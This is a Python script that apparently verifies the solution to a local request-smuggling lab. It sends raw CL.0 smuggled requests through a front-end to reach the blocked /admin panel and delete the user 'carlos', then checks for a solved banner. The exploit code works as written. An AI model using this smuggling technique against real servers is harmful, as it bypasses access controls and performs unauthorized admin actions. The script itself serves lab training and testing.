#!/usr/bin/env python3
"""
Verify: CL.0 request smuggling (back-end ignores Content-Length on some
endpoints) → access /admin → delete carlos.

Mirrors the official solution:
  1. Probe: POST /resources/... whose body is a partial "GET /hopefully404"
     request → the follow-up request is answered with the 404 of the
     smuggled prefix (proves back-end ignored the Content-Length).
  2. Retarget the smuggled prefix at /admin → the back-end answers the admin
     panel (the front-end blocks direct /admin access).
  3. Smuggle GET /admin/delete?username=carlos → carlos deleted → solved.

Pure sockets: we control CL framing on the front-end side.
"""
import socket
import time

FRONT = ("127.0.0.1", 3500)
HOST = "academy.lvh.me:3500"


def send(raw: bytes) -> bytes:
    s = socket.create_connection(FRONT, timeout=8)
    s.sendall(raw)
    data = b""
    try:
        while True:
            c = s.recv(65536)
            if not c:
                break
            data += c
    except socket.timeout:
        pass
    s.close()
    return data


def status(resp: bytes):
    return resp.split(b"\r\n", 1)[0].decode() if resp else "(no response)"


def main():
    # Direct /admin is blocked by the front-end
    r = send(b"GET /admin HTTP/1.1\r\nHost: " + HOST.encode() + b"\r\n\r\n")
    print("[0] direct GET /admin ->", status(r))

    # ---- Step 1: probe CL.0 on /resources --------------------------------
    # The body is a real, accurate Content-Length — we don't tamper with it.
    prefix = b"GET /hopefully404 HTTP/1.1\r\nFoo: x"
    body_payload = prefix  # as in the lab: no trailing CRLF, follow-up completes it
    outer = (
        b"POST /resources/images/blog.svg HTTP/1.1\r\n"
        + f"Host: {HOST}\r\n".encode()
        + b"Content-Type: application/x-www-form-urlencoded\r\n"
        + b"Content-Length: " + str(len(body_payload)).encode() + b"\r\n"
        + b"Connection: keep-alive\r\n\r\n"
        + body_payload
    )
    follow = b"GET / HTTP/1.1\r\nHost: " + HOST.encode() + b"\r\n\r\n"

    s = socket.create_connection(FRONT, timeout=8)
    s.sendall(outer)
    time.sleep(0.3)
    s.sendall(follow)       # innocent follow-up request
    data = b""
    try:
        while True:
            c = s.recv(65536)
            if not c:
                break
            data += c
    except socket.timeout:
        pass
    s.close()
    print("\n[1] CL.0 probe (POST /resources + follow-up GET /):")
    # the follow-up response should be the smuggled prefix's 404
    resp2 = data.split(b"HTTP/1.1", 2)[2] if data.count(b"HTTP/1.1") >= 2 else data
    print("    follow-up response:", status(resp2))
    cl0_confirmed = b"404" in resp2.split(b"\r\n", 1)[0]
    print("    -> CL.0 confirmed:", cl0_confirmed)

    # ---- Step 2: smuggle /admin -----------------------------------------
    prefix2 = b"GET /admin HTTP/1.1\r\nFoo: x"
    outer2 = (
        b"POST /resources/images/blog.svg HTTP/1.1\r\n"
        + f"Host: {HOST}\r\n".encode()
        + b"Content-Type: application/x-www-form-urlencoded\r\n"
        + b"Content-Length: " + str(len(prefix2)).encode() + b"\r\n"
        + b"Connection: keep-alive\r\n\r\n"
        + prefix2
    )
    s = socket.create_connection(FRONT, timeout=8)
    s.sendall(outer2)
    time.sleep(0.3)
    s.sendall(follow)
    data = b""
    try:
        while True:
            c = s.recv(65536)
            if not c:
                break
            data += c
    except socket.timeout:
        pass
    s.close()
    resp2 = data.split(b"HTTP/1.1", 2)[2] if data.count(b"HTTP/1.1") >= 2 else data
    print("\n[2] smuggled GET /admin -> follow-up response:", status(resp2))
    admin_ok = b"Admin" in resp2
    print("    -> admin panel reached:", admin_ok)

    # ---- Step 3: delete carlos ------------------------------------------
    prefix3 = b"GET /admin/delete?username=carlos HTTP/1.1\r\nFoo: x"
    outer3 = (
        b"POST /resources/images/blog.svg HTTP/1.1\r\n"
        + f"Host: {HOST}\r\n".encode()
        + b"Content-Type: application/x-www-form-urlencoded\r\n"
        + b"Content-Length: " + str(len(prefix3)).encode() + b"\r\n"
        + b"Connection: keep-alive\r\n\r\n"
        + prefix3
    )
    s = socket.create_connection(FRONT, timeout=8)
    s.sendall(outer3)
    time.sleep(0.3)
    s.sendall(follow)
    data = b""
    try:
        while True:
            c = s.recv(65536)
            if not c:
                break
            data += c
    except socket.timeout:
        pass
    s.close()
    resp3 = data.split(b"HTTP/1.1", 2)[2] if data.count(b"HTTP/1.1") >= 2 else data
    print("\n[3] smuggled GET /admin/delete?username=carlos -> follow-up:", status(resp3))
    deleted_ok = b"deleted" in resp3
    print("    -> carlos deleted:", deleted_ok)

    # ---- Step 4: solved banner on the home page -------------------------
    r = send(b"GET / HTTP/1.1\r\nHost: " + HOST.encode() + b"\r\n\r\n")
    solved = b"Congratulations" in r
    print("\n[4] home page shows solved banner:", solved)

    print("\nRESULT:", "SOLVED" if cl0_confirmed and admin_ok and deleted_ok and solved else "NOT SOLVED")


if __name__ == "__main__":
    main()